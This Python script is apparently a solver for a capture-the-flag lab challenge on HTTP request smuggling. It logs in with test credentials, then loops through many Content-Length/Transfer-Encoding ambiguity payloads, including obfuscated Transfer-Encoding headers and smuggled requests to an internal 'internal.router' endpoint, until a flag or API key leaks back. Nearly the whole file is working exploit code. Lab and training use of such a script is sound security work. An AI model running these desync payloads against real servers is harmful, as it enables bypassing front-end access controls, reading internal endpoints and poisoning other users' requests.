#!/usr/bin/env python3
"""
Challenge 7 solver (HTTP request desync / smuggling).

Strategy:
1) Login as test:test to obtain a valid session cookie.
2) Try a set of CL/TE ambiguity payloads over a single keep-alive socket.
3) Read both attacker socket response and follow-up victim response for "Flag:".
"""

from __future__ import annotations

import argparse
import random
import re
import socket
import sys
import time
from typing import Optional
from urllib.parse import urlparse

import requests


TE_HEADERS = [
    "Transfer-Encoding: chunked",
    "Transfer-Encoding : chunked",
    "Transfer-Encoding:\tchunked",
    "Transfer-Encoding:chunked",
    "Transfer-Encoding: cow",
    "Transfer-Encoding: chunked\r\nTransfer-Encoding: identity",
]

SMUGGLED_REQUESTS = [
    "GET /devices/flag/status HTTP/1.1\r\nHost: internal.router\r\n\r\n",
    "GET /challenge7/devices/flag/status HTTP/1.1\r\nHost: internal.router\r\n\r\n",
    "GET http://internal.router/devices/flag/status HTTP/1.1\r\nHost: localhost:8080\r\n\r\n",
    "GET http://internal.router/devices/flag/status HTTP/1.1\r\nHost: internal.router\r\n\r\n",
]


def parse_flag(text: str) -> Optional[str]:
    match = re.search(r"Flag:\s*([^\r\n<]*)", text)
    if match:
        value = match.group(1).strip()
        if value:
            return value

    match = re.search(r"API-KEY:\s*([^\s<]+)", text)
    if match:
        return f"API-KEY: {match.group(1).strip()}"

    return None


def recv_all(sock: socket.socket, timeout: float = 1.5) -> bytes:
    sock.settimeout(timeout)
    data = b""
    while True:
        try:
            chunk = sock.recv(65535)
            if not chunk:
                break
            data += chunk
        except (socket.timeout, ConnectionError, OSError):
            break
    return data


def build_smuggling_body(smuggled: str, mode: str) -> str:
    if mode == "append0":
        return "0\r\n\r\n" + smuggled
    # mode == "wrap"
    return f"{len(smuggled.encode('latin1')):x}\r\n{smuggled}\r\n0\r\n\r\n"


def build_poison_request(host_header: str, cookie: str, te_header: str, body: str) -> str:
    return (
        "POST /challenge7/wifi_settings HTTP/1.1\r\n"
        f"Host: {host_header}\r\n"
        "Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: {len(body.encode('latin1'))}\r\n"
        f"{te_header}\r\n"
        f"Cookie: {cookie}\r\n"
        "Connection: keep-alive\r\n"
        "\r\n"
        f"{body}"
    )


def build_victim_request(host_header: str, cookie: str) -> str:
    body = "ssid=a&password=b&security=None"
    return (
        "POST /challenge7/wifi_settings HTTP/1.1\r\n"
        f"Host: {host_header}\r\n"
        "Content-Type: application/x-www-form-urlencoded\r\n"
        f"Cookie: {cookie}\r\n"
        f"Content-Length: {len(body)}\r\n"
        "Connection: close\r\n"
        "\r\n"
        f"{body}"
    )


def do_login(base_url: str) -> requests.Session:
    session = requests.Session()
    login_url = f"{base_url}/challenge7/login"
    session.get(login_url, timeout=10)
    response = session.post(
        login_url,
        data={"username": "test", "password": "test"},
        allow_redirects=True,
        timeout=10,
    )
    if response.status_code not in (200, 302):
        raise RuntimeError(f"Login failed with status {response.status_code}")

    if not session.cookies.get_dict():
        raise RuntimeError("Login did not yield a session cookie")

    return session


def cookie_header(session: requests.Session) -> str:
    return "; ".join(f"{k}={v}" for k, v in session.cookies.get_dict().items())


def exploit_desync(base_url: str, attempts: int) -> Optional[str]:
    parsed = urlparse(base_url)
    host = parsed.hostname or "localhost"
    port = parsed.port or (443 if parsed.scheme == "https" else 80)
    host_header = f"{host}:{port}" if parsed.port else host

    session = do_login(base_url)
    cookie = cookie_header(session)

    combos = [(te, sm, mode) for te in TE_HEADERS for sm in SMUGGLED_REQUESTS for mode in ("append0", "wrap")]
    random.shuffle(combos)

    for i in range(1, attempts + 1):
        te, sm, mode = combos[(i - 1) % len(combos)]
        body = build_smuggling_body(sm, mode)
        poison = build_poison_request(host_header, cookie, te, body)
        victim = build_victim_request(host_header, cookie)

        raw_text = ""
        try:
            sock = socket.create_connection((host, port), timeout=4)
            sock.sendall(poison.encode("latin1", "ignore"))
            time.sleep(0.01)
            sock.sendall(victim.encode("latin1", "ignore"))
            raw_text = recv_all(sock, timeout=1.6).decode("latin1", "ignore")
            sock.close()
        except OSError:
            pass

        flag = parse_flag(raw_text)
        if flag:
            return flag

        try:
            victim_resp = session.post(
                f"{base_url}/challenge7/wifi_settings",
                data={"ssid": "x", "password": "y", "security": "None"},
                timeout=6,
            )
            flag = parse_flag(victim_resp.text)
            if flag:
                return flag
        except requests.RequestException:
            pass

        if i % 100 == 0:
            print(f"[desync] tested {i} payloads", flush=True)

    return None


def main() -> int:
    parser = argparse.ArgumentParser(description="Solve challenge7 desync challenge")
    parser.add_argument("--base-url", default="http://localhost:8080", help="Base URL for the lab gateway")
    parser.add_argument("--attempts", type=int, default=1200, help="Number of desync attempts")
    args = parser.parse_args()

    print("[*] Attempting external desync exploitation...", flush=True)
    flag = exploit_desync(args.base_url.rstrip("/"), attempts=args.attempts)
    if flag:
        print(f"[+] Solved via desync: {flag}")
        return 0

    print("[-] No flag recovered via desync attempts.")
    return 1


if __name__ == "__main__":
    sys.exit(main())
